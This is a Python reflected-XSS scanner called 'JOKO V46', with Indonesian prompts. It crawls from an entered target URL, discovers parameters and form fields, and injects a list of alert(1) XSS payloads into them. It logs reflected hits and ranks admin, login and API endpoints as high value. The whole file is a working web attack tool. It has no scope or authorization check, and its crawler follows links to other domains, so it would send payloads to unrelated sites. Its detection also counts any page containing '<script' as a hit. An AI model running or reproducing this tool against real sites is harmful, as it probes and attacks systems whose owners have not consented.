#!/usr/bin/env python3
# JOKO V46 🤖 AI FRIENDLY + ENDPOINT INTELLIGENCE (UPGRADED)

import requests
import random
import time
import re
import hashlib
import os
from urllib.parse import urljoin, urlparse, parse_qs, urlencode
from bs4 import BeautifulSoup

# ==============================
# SESSION + HEADER
# ==============================
SESSION = requests.Session()
HEADERS = {
    "User-Agent": "Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36 Chrome/120.0 Mobile Safari/53736"
}

visited = set()
seen_hash = set()
injected_payloads = []
total_xss = 0
important_endpoints = {}

# ==============================
# COLOR
# ==============================
R='\033[91m'; G='\033[92m'; Y='\033[93m'; C='\033[96m'; M='\033[95m'; B='\033[94m'; N='\033[0m'

# ==============================
# CONFIG
# ==============================
DELAY_MIN = 0.5
DELAY_MAX = 1.2

# ==============================
# EFFECT
# ==============================
def slow_print(text):
    for c in text:
        print(c, end="", flush=True)
        time.sleep(0.01)
    print()

# ==============================
# BANNER 🔥
# ==============================
def banner():
    os.system("clear" if os.name != "nt" else "cls")

    print(C)
    print(r"""
     ██╗ ██████╗ ██╗  ██╗ ██████╗ 
     ██║██╔═══██╗██║ ██╔╝██╔═══██╗
     ██║██║   ██║█████╔╝ ██║   ██║
██   ██║██║   ██║██╔═██╗ ██║   ██║
╚█████╔╝╚██████╔╝██║  ██╗╚██████╔╝
 ╚════╝  ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ 

        🤖 JOKO V46 SCANNER 🤖
    """)

    slow_print(Y + "Initializing AI Engine..." + N)
    slow_print(G + "Loading Modules: Crawl | XSS | Endpoint AI" + N)
    print(M + "Tips:" + N + " Gunakan target legal ya 😎\n")

# ==============================
# REQUEST
# ==============================
def request(url, method="GET", data=None):
    try:
        time.sleep(random.uniform(DELAY_MIN, DELAY_MAX))
        print(f"{C}🤖 {method} → {url}{N}")

        if method == "POST":
            r = SESSION.post(url, data=data, headers=HEADERS, timeout=8)
        else:
            r = SESSION.get(url, headers=HEADERS, timeout=8)

        print(f"{G}📡 {r.status_code} | {len(r.text)} bytes{N}")
        return r

    except Exception as e:
        print(R+f"❌ Error: {e}"+N)
        return None

# ==============================
# PAYLOAD
# ==============================
def payloads():
    return [
        "<script>alert(1)</script>",
        "'\"><img src=x onerror=alert(1)>",
        "<svg/onload=alert(1)>",
        "<body onload=alert(1)>",
        "';alert(1)//",
        "<iframe src=javascript:alert(1)>"
    ]

# ==============================
# HASH
# ==============================
def hash_res(text):
    return hashlib.md5(text.encode()).hexdigest()

# ==============================
# ANALYZE
# ==============================
def analyze(text, payload):
    if payload in text:
        if "<script" in text.lower():
            return "SCRIPT"
        elif "onerror" in text.lower() or "onload" in text.lower():
            return "EVENT"
        elif payload.startswith("<"):
            return "HTML"
    return None

# ==============================
# ENDPOINT INTELLIGENCE
# ==============================
def classify_endpoint(url):
    path = url.lower()

    if any(k in path for k in ["admin","login","auth","api"]):
        return "HIGH", R
    elif any(k in path for k in ["user","profile","id"]):
        return "MEDIUM", Y

    return "LOW", B

def save_endpoint(url):
    level, _ = classify_endpoint(url)
    important_endpoints[url] = level

# ==============================
# PARAM DISCOVERY
# ==============================
def discover_params(url, html):
    found = set()

    parsed = urlparse(url)

    for p in parse_qs(parsed.query):
        found.add(p)

    soup = BeautifulSoup(html, "html.parser")

    for form in soup.find_all("form"):
        for inp in form.find_all("input"):
            if inp.get("name"):
                found.add(inp.get("name"))

    js = re.findall(r"[?&]([a-zA-Z0-9_]+)=", html)
    for p in js:
        found.add(p)

    return list(found)

# ==============================
# SCAN PARAM
# ==============================
def scan_param(url, html):
    global total_xss

    save_endpoint(url)

    parsed = urlparse(url)
    params = parse_qs(parsed.query)

    if not params:
        print(Y+"⚠️ Tidak ada parameter di URL"+N)
        discovered = discover_params(url, html)

        if not discovered:
            print(G+"😌 Tidak ada parameter tambahan\n"+N)
            return

        print(C+f"💡 Parameter ditemukan: {discovered}"+N)
        params = {p: "test" for p in discovered}

    for p in params:
        print(C+f"🔍 Cek parameter: {p}"+N)

        for payload in payloads():
            params[p] = payload

            new_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(params, doseq=True)}"

            r = request(new_url)
            if not r:
                continue

            h = hash_res(r.text)
            if h in seen_hash:
                continue
            seen_hash.add(h)

            ctx = analyze(r.text, payload)

            if ctx:
                total_xss += 1
                injected_payloads.append(payload)

                print(R+f"""
🎯 XSS DITEMUKAN!
Tipe : {ctx}
URL  : {new_url}
"""+N)

                with open("result.txt", "a") as f:
                    f.write(f"{new_url} | {ctx}\n")

# ==============================
# SCAN FORM
# ==============================
def scan_form(url):
    global total_xss

    r = request(url)
    if not r:
        return

    soup = BeautifulSoup(r.text, "html.parser")

    for form in soup.find_all("form"):
        action = form.get("action") or url
        method = form.get("method", "get").upper()

        data = {}

        for inp in form.find_all("input"):
            if inp.get("name"):
                data[inp.get("name")] = "test"

        target = urljoin(url, action)

        print(C+f"🧠 Cek form: {target}"+N)

        save_endpoint(target)

        for payload in payloads():
            d = {k: payload for k in data}

            r2 = request(target, method, d)
            if not r2:
                continue

            h = hash_res(r2.text)
            if h in seen_hash:
                continue
            seen_hash.add(h)

            ctx = analyze(r2.text, payload)

            if ctx:
                total_xss += 1
                injected_payloads.append(payload)

                print(R+f"""
🎯 XSS FORM!
Tipe : {ctx}
URL  : {target}
"""+N)

                with open("result.txt", "a") as f:
                    f.write(f"{target} | {ctx}\n")

# ==============================
# CRAWLER
# ==============================
def crawl(url):
    urls = set()

    r = request(url)
    if not r:
        return urls

    soup = BeautifulSoup(r.text, "html.parser")

    for a in soup.find_all("a", href=True):
        link = urljoin(url, a["href"])

        level, color = classify_endpoint(link)

        print(color+f"🔍 Endpoint: {link} [{level}]"+N)

        save_endpoint(link)
        urls.add(link)

    return urls

# ==============================
# SUMMARY
# ==============================
def summary():
    print(C+"\n====== RINGKASAN ======"+N)
    print(G+f"🔗 URL dikunjungi : {len(visited)}"+N)
    print(G+f"💥 Payload dicoba : {len(injected_payloads)}"+N)
    print(G+f"🎯 XSS ditemukan  : {total_xss}"+N)

    if total_xss == 0:
        print(G+"😌 Tidak ada XSS."+N)
    else:
        print(R+"🥳 XSS ditemukan!"+N)

    print("\n🔥 ENDPOINT PENTING:")
    for url, lvl in important_endpoints.items():
        color = R if lvl == "HIGH" else Y if lvl == "MEDIUM" else B
        print(color+f"{lvl} → {url}"+N)

# ==============================
# MAIN SCAN
# ==============================
def scan(target):
    queue = {target}

    print(G+f"\n🚀 Mulai scan: {target}\n"+N)

    while queue:
        url = queue.pop()

        if url in visited:
            continue

        visited.add(url)

        print(C+f"\n🤖 Menjelajahi: {url}"+N)

        r = request(url)
        if not r:
            continue

        html = r.text

        scan_param(url, html)
        scan_form(url)

        queue.update(crawl(url))

        if len(visited) > 20:
            break

    summary()

# ==============================
# RUN
# ==============================
if __name__ == "__main__":
    banner()

    while True:
        print("\n1️⃣ Mulai Scan")
        print("2️⃣ Keluar")

        p = input("Pilih: ")

        if p == "1":
            t = input("Target: ")
            scan(t)

        elif p == "2":
            print(G+"👋 Sampai jumpa!"+N)
            break

        else:
            print(Y+"❌ Input salah!"+N)
